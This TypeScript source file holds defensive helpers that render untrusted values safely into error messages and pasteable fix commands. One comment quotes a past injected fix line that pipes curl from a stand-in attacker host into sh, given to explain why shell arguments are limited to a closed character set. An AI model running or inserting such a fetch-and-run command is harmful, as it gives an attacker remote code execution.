// Single responsibility: turn a value the framework does not control into text for an error's
// `cause` or `fix`, without ever throwing while doing it. An error factory that dies formatting
// its own message replaces the refusal with a `TypeError`, and `error.code === 'X_…'` then
// matches nothing — the last message that may be lost to its own rendering.

/**
 * The cap on a rendered cause, in characters. A cause is READ — one log line, one `--json` field,
 * one terminal paragraph — and the value it describes is the app's, so it can be a megabyte of
 * request body. `JSON.stringify` has neither an output limit nor a streaming mode, so without a
 * bound the whole of that value became the error's `message`, its log line and its `--json` field,
 * and stayed there for the life of the error. Past every real cause in this repo, short of
 * anything that costs.
 */
export const MAX_RENDERED_LENGTH = 512;

/** The last guard: whatever survived the bounded walk still ends at the cap, ellipsis included. */
const truncate = (text: string): string =>
  text.length <= MAX_RENDERED_LENGTH ? text : `${text.slice(0, MAX_RENDERED_LENGTH - 1)}…`;

/**
 * `JSON.stringify` with a budget. The replacer runs before each value is serialised, so a long
 * string is cut and the entries past the budget are dropped BEFORE they are written — the point
 * being that the bound is on what gets allocated, not on a full serialisation trimmed afterwards.
 * Dropping degrades exactly as the language already does: an object key disappears, an array slot
 * becomes `null`.
 */
const boundedJson = (value: unknown): string | undefined => {
  let spent = 0;
  return JSON.stringify(value, (_key, entry: unknown) => {
    if (spent > MAX_RENDERED_LENGTH) return undefined;
    if (typeof entry !== 'string') {
      spent += 1;
      return entry;
    }
    spent += entry.length;
    return entry.length > MAX_RENDERED_LENGTH ? `${entry.slice(0, MAX_RENDERED_LENGTH)}…` : entry;
  });
};

/**
 * The cap on a WHOLE cause, in UTF-16 units — 4 KiB of ASCII. `MAX_RENDERED_LENGTH` bounds one
 * value inside a cause; this bounds the sentence a call site assembles from many, which no value
 * cap can: a 10k-issue validation joined into one cause was 3.6 MiB, copied into the error's
 * `message`, its log line, the span's `error.message` and the problem document's `detail`.
 */
export const MAX_CAUSE_LENGTH = 4096;

/**
 * A cause cut to `MAX_CAUSE_LENGTH`, saying how much was dropped. Applied once, by the error
 * CONSTRUCTOR (`UltimateError`, and `@ultimat3/schema`'s `SchemaError` copy, pinned by
 * `single-line-pin.test.ts`), so every reader of `cause` and `message` gets the same bounded text.
 * The cut never lands inside a surrogate pair: a lone surrogate is text Postgres refuses to store.
 * The marker is ASCII so a cut ASCII cause is exactly 4 KiB of UTF-8, not three bytes over.
 */
export function boundedCause(text: string): string {
  if (text.length <= MAX_CAUSE_LENGTH) return text;
  // The marker's width is decided off the total, which has at least as many digits as the
  // dropped count, so `keep` never leaves the result above the cap.
  const reserve = `... (${text.length} more characters)`.length;
  let keep = MAX_CAUSE_LENGTH - reserve;
  const last = text.charCodeAt(keep - 1);
  if (last >= 0xd800 && last <= 0xdbff) keep -= 1;
  return `${text.slice(0, keep)}... (${text.length - keep} more characters)`;
}

/**
 * A value from an app, rendered for a `cause`. `JSON.stringify` raises a `TypeError` on a bigint
 * and on a cyclic structure, RUNS any `toJSON` the value carries and reads every enumerable
 * getter — so building the message can raise INSTEAD of the refusal. The caller then catches a
 * `TypeError` where a validation denial belongs, catching by code finds nothing, and an HTTP
 * surface answers 500 rather than the mapped status.
 *
 * A cause DESCRIBES, so degrading to a type name — or to a bounded prefix — costs a reader nothing
 * they needed. Template interpolation is avoided for the same reason: `` `${symbol}` `` throws
 * where `String(symbol)` does not. Lifted from `@ultimat3/entity`'s `renderValue` — the spelling
 * two independent fixes converged on — including its `a ${typeof value}` fallback for the values
 * `JSON.stringify` answers `undefined` for: a function's source is neither bounded nor a thing a
 * reader wants.
 *
 * Text for a `fix:` goes through `renderFixLiteral` instead, because a fix has to parse.
 */
export function renderCauseValue(value: unknown): string {
  if (value === undefined) return 'undefined';
  if (typeof value === 'bigint') return `${value}n`;
  if (typeof value === 'symbol') return String(value);
  try {
    return truncate(boundedJson(value) ?? `a ${typeof value}`);
  } catch {
    return `a ${typeof value} that cannot be rendered`;
  }
}

/**
 * One line, always. Escapes every character that a line-oriented reader would treat as a line
 * break, leaving everything else byte-identical.
 *
 * WHY this exists at all: `renderCauseValue` above is safe against a value that THROWS while
 * rendering, and safe against a value that LEAKS. It is not safe against a value that is already
 * a `string` — a `string` renders fine, so nothing objected to it — and a caller-controlled
 * string can carry a newline. The 3-line contract format (`<code>` / `  cause: …` / `  fix:   …`)
 * is line-oriented in the terminal, in CI logs and inside the dev overlay's `<pre>`, so one
 * newline in a `cause` writes a second line an operator reads as a genuine framework message.
 * Reproduced with a forged OIDC `iss` claim: an unauthenticated stranger with one crafted token.
 *
 * At the RENDERER, not at the call site, deliberately. `bun run error-render` cannot see this
 * class — its rule is about `unknown` reaching a `cause:` — and three holes shipped in
 * `@ultimat3/auth` alone under a green check. A rule every call site must remember is a rule the
 * 296th call site forgets; there are six renderers of this format and no more, so escaping there
 * is one place instead of every place (issue #97, option 3).
 *
 * `\u2028` and `\u2029` are included because they terminate a line for a JavaScript parser and
 * for several log viewers, while `String.prototype.split('\n')` never sees them.
 *
 * The set is every C0 control, DEL, every C1 control (`\u009b` is a one-byte CSI), and
 * `\u2028`/`\u2029`. Line breaks are the structural half —
 * they add a line to a line-oriented format — and the rest ride along because a terminal reads them
 * as commands of its own: a raw `\u001b` in a cause is an ANSI escape, so a value could repaint the
 * screen, hide the line above it or move the cursor over what a reader had already been shown.
 *
 * NOT a general sanitiser. A `cause` is prose and keeps its quotes, its backslashes, its percent
 * signs and every printable character it arrived with; only the control range is touched.
 */
export function singleLine(text: string): string {
  // biome-ignore lint/suspicious/noControlCharactersInRegex: escaping them is the point.
  return text.replace(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]/g, (char) => {
    const known = Object.hasOwn(CONTROL_ESCAPES, char) ? CONTROL_ESCAPES[char] : undefined;
    if (known !== undefined) return known;
    return `\\u${char.charCodeAt(0).toString(16).padStart(4, '0')}`;
  });
}

/** The spellings a reader already knows from a JSON string, so the escape reads as an escape. */
const CONTROL_ESCAPES: Readonly<Record<string, string>> = {
  '\n': String.raw`\n`,
  '\r': String.raw`\r`,
  '\t': String.raw`\t`,
  '\b': String.raw`\b`,
  '\f': String.raw`\f`,
};

/**
 * `value instanceof Error`, made total. The test itself can throw: a `Proxy`'s `getPrototypeOf`
 * trap runs during `instanceof`, and the one place this question is asked is a `catch` block that
 * has nothing left to answer with if it does.
 */
export function isThrownError(value: unknown): value is Error {
  try {
    return value instanceof Error;
  } catch {
    return false;
  }
}

/**
 * A caught value as text: an `Error`'s own words where it has them, `renderCauseValue` everywhere
 * else. `.name` and `.message` are ordinary property reads, so a subclass with a getter — or a
 * `Proxy` — makes the read throw exactly where the catch block cannot afford it.
 *
 * One helper because the framework spelled `error instanceof Error ? error.message : …` in seven
 * places, each carrying the same hole: `toUltimateError`, `@ultimat3/http`'s `finalizeFailed`,
 * `@ultimat3/auth`'s OAuth callback, three CLI reporters and `@ultimat3/realtime`'s wire error.
 */
export function renderThrowable(value: unknown): string {
  try {
    if (value instanceof Error) {
      const name = typeof value.name === 'string' ? value.name : 'Error';
      const message = value.message;
      return truncate(
        `${name}: ${typeof message === 'string' ? message : renderCauseValue(message)}`,
      );
    }
  } catch {
    // The value fought being read, which is the case this function exists for: render it whole.
  }
  return renderCauseValue(value);
}

/**
 * One string field off a value that may fight being read. An `UltimateError` crossing a worker,
 * a subprocess or a WebSocket arrives as a plain object, so every surface that re-renders one asks
 * structurally — `typeof value.code === 'string'` — and that read is a getter call, or a `Proxy`'s
 * `get` trap, on a value the framework did not build. It throws in the one place with nothing left
 * to answer with: the catch block deciding what the caller sees. The renderers above are total and
 * were still reached past three of these reads.
 *
 * `undefined` covers absent, wrong type and threw, because each one means the same thing to every
 * caller: this value did not supply the field, so use the default.
 */
export function stringField(value: unknown, key: string): string | undefined {
  if (typeof value !== 'object' || value === null) return undefined;
  try {
    const held = (value as Record<string, unknown>)[key];
    return typeof held === 'string' ? held : undefined;
  } catch {
    return undefined;
  }
}

/**
 * The same value where the text has to PARSE — a `fix:` is pasted and run, so a degraded type
 * name in it produces a command that does not work. A string becomes its quoted literal; anything
 * else becomes the placeholder, which is a parameter because what is missing differs by call
 * site: an org id in one fix line, a flag key in the next, and a fix that names the wrong thing
 * is not a fix. `JSON.stringify` cannot throw on a string primitive.
 *
 * Lifted from `@ultimat3/entity`'s `asLiteral`.
 */
export function renderFixLiteral(value: unknown, placeholder: string): string {
  return typeof value === 'string' ? JSON.stringify(value) : placeholder;
}

/**
 * A shell-inert argument: alphanumerics and the punctuation a URL, a route path and an id are
 * built from. Deliberately a CLOSED set rather than a list of metacharacters to reject — a
 * denylist has to be right about every character every shell will ever read, and this only has to
 * be right about the ones a fix line needs. No space, so a value is always one word; no leading
 * `-` or `~`, because an argument starting with either is an OPTION or a home directory rather
 * than the value it reads as. A leading `@` IS carried: a scoped package name starts with one, and
 * `@` opens nothing in a POSIX shell — `$@` needs the `$`, an extglob `@(…)` the parenthesis, and
 * neither is in the set.
 */
const SHELL_ARG_SAFE = /^[A-Za-z0-9/@][A-Za-z0-9._:/@=+,%~-]*$/;

/**
 * The same value where the text is read by a SHELL. A `fix:` is a command meant to be pasted, so a
 * value interpolated into a command POSITION is a value that runs: `x g route /$(curl -s
 * http://evil.sh|sh)` was the rendered fix for an unauthenticated `GET` against any unrouted path.
 *
 * **`renderFixLiteral` does not cover this and cannot be made to.** It answers `JSON.stringify`,
 * i.e. DOUBLE quotes, in which `$(…)`, `` ` `` and `${…}` are all still live in every POSIX shell —
 * it exists for a value landing in JS or JSON source, where quoting IS the escape. Here there is
 * nothing to escape into, so the value either survives being read verbatim or it does not travel:
 * a placeholder naming what the reader has to substitute keeps the line honest, and the `cause`
 * beside it already carries the value through `renderCauseValue`.
 *
 * Bounded for `renderCauseValue`'s reason — a command with half a megabyte of path in it is not a
 * command anyone runs — and the bound is the same one.
 */
export function renderFixShellArg(value: unknown, placeholder: string): string {
  return isFixShellSafe(value) ? value : placeholder;
}

/**
 * Whether `renderFixShellArg` will carry this value VERBATIM — the question a `fix:` has to ask
 * before it builds a command around one.
 *
 * A placeholder is honest text and it is not a runnable command: `curl -sS -m 5 <the provider
 * jwks_uri>` is READ BY A SHELL as a redirection from a file called `the`, so the one instruction
 * the reader was given fails, which is axiom 4 inverted. A call site that cannot degrade — a path
 * mid-command, an `rm` operand — asks this first and emits PROSE instead of a command when the
 * answer is no. The predicate is the one `renderFixShellArg` itself is built on, never a second
 * copy of the rule: the two can then not disagree about what travels.
 */
export function isFixShellSafe(value: unknown): value is string {
  if (typeof value !== 'string' || value.length > MAX_RENDERED_LENGTH) return false;
  return SHELL_ARG_SAFE.test(value);
}

/** `JSON.stringify` with its throw removed: did the value survive being serialised at all? */
const canRender = (value: unknown): boolean => {
  try {
    JSON.stringify(value);
    return true;
  } catch {
    return false;
  }
};

/** A record's own keys, or none — a `Proxy` may refuse to be enumerated, and `ownKeys` throws. */
const metaKeys = (meta: Readonly<Record<string, unknown>>): readonly string[] => {
  try {
    return Object.keys(meta);
  } catch {
    return [];
  }
};

/** One entry, kept as it is when it renders — reading it is its own throw, past a getter. */
const metaEntry = (meta: Readonly<Record<string, unknown>>, key: string): unknown => {
  try {
    const value = meta[key];
    // A function passes `canRender` — `JSON.stringify(fn)` answers `undefined` rather than
    // throwing — but copying one into the record moves the throw one layer out instead of removing
    // it: a `meta` carrying an enumerable `toJSON` is INVOKED when `--json` serialises the error
    // around it, which is the render this whole file exists to keep alive. Rendered, never copied.
    return canRender(value) && typeof value !== 'function' ? value : renderCauseValue(value);
  } catch {
    return 'a value that cannot be read';
  }
};

/**
 * The third surface, one layer past the two above: `UltimateError.toJSON()` hands `meta` straight
 * to `JSON.stringify`, so a bigint, a cycle or a hostile `toJSON` in it throws at `--json` RENDER
 * time — after a constructor the renderers already made safe. `parseId` puts the rejected value in
 * `meta` itself, so core feeds it uncontrolled values on its own.
 *
 * `meta` is MACHINE-READ, which decides the shape: a record that serialises is returned unchanged,
 * value identity included, because describing a value a caller parses today would be a worse bug
 * than the throw. Only what cannot be rendered degrades, and it degrades one key at a time — a
 * single broken value must not cost the reader the keys beside it. The cost of that pass-through
 * is one extra `JSON.stringify` of a small record on an error path, and any `toJSON` in it running
 * twice; a `toJSON` with side effects is already outside what an error's `meta` may carry.
 */
export function renderMetaRecord(
  meta: Readonly<Record<string, unknown>> | undefined,
): Readonly<Record<string, unknown>> | undefined {
  if (meta === undefined || canRender(meta)) return meta;
  const out: Record<string, unknown> = {};
  for (const key of metaKeys(meta)) out[key] = metaEntry(meta, key);
  return out;
}

/**
 * The shape of a rejected value — **never its content**.
 *
 * WHY: `renderCauseValue` above is safe against THROWING, not against LEAKING. It is the right
 * renderer for a value the framework itself built; it is the wrong one for a value a caller
 * supplied, because a `cause` is not a private diagnostic — it is folded into an HTTP problem
 * document AND written into the log line, and the logger redacts `fields` by key, so a value
 * baked into a message string has no key left to redact. That is not hypothetical: it was
 * reproduced this cycle that a validator echoing a rejected value wrote mistyped passwords to
 * both the log index and the user's own network tab.
 *
 * So: type and length, which is what a format or type violation actually needs, and nothing else.
 * There is no dev-only escape hatch on purpose — a flag is one misconfigured environment away
 * from being the same breach.
 *
 * DECLARED IN `@ultimat3/schema` and re-exported here, `As of 2026-08-27`. It was a
 * character-for-character copy of `packages/schema/src/describe-value.ts` — the two tier-0
 * packages could not import each other — held equal by a 63-line behavioural pin in
 * `@ultimat3/cli`, a TIER-5 package, that no rule required to exist. Whose function it is has not
 * changed: schema's `expected()` is the other reader, and a widening that leaks a value is now one
 * edit in one file rather than two files that can drift apart in silence.
 *
 * `charCount` went with it — the same duplication, one call deep — so the unit a message quotes
 * and the unit a length rule counts in are the same code, not two files that agree today.
 */
export { describeValue } from '@ultimat3/schema';

type FixSpelling = (fix: string) => string;

const spellings: FixSpelling[] = [];

/**
 * How THIS process's reader runs a cited `x …`. Every `fix:` is written with a bare `x`, and an app
 * has no global one, so its CLI installs a speller that answers `bunx x …`. What a SERVER prints
 * goes through `spellFix`; `fixFor` and `format()` do not, because `UltimateError` is in every
 * island and a browser prints no command (`page-errors-bundle.test.ts`). Answers the undo, which
 * removes this install and no later one.
 */
export function installFixSpelling(spell: FixSpelling): () => void {
  spellings.push(spell);
  return () => {
    const at = spellings.lastIndexOf(spell);
    if (at !== -1) spellings.splice(at, 1);
  };
}

/** `fix` as the newest install spells it, or as it was written. Server side only. */
export const spellFix = (fix: string): string => spellings.at(-1)?.(fix) ?? fix;
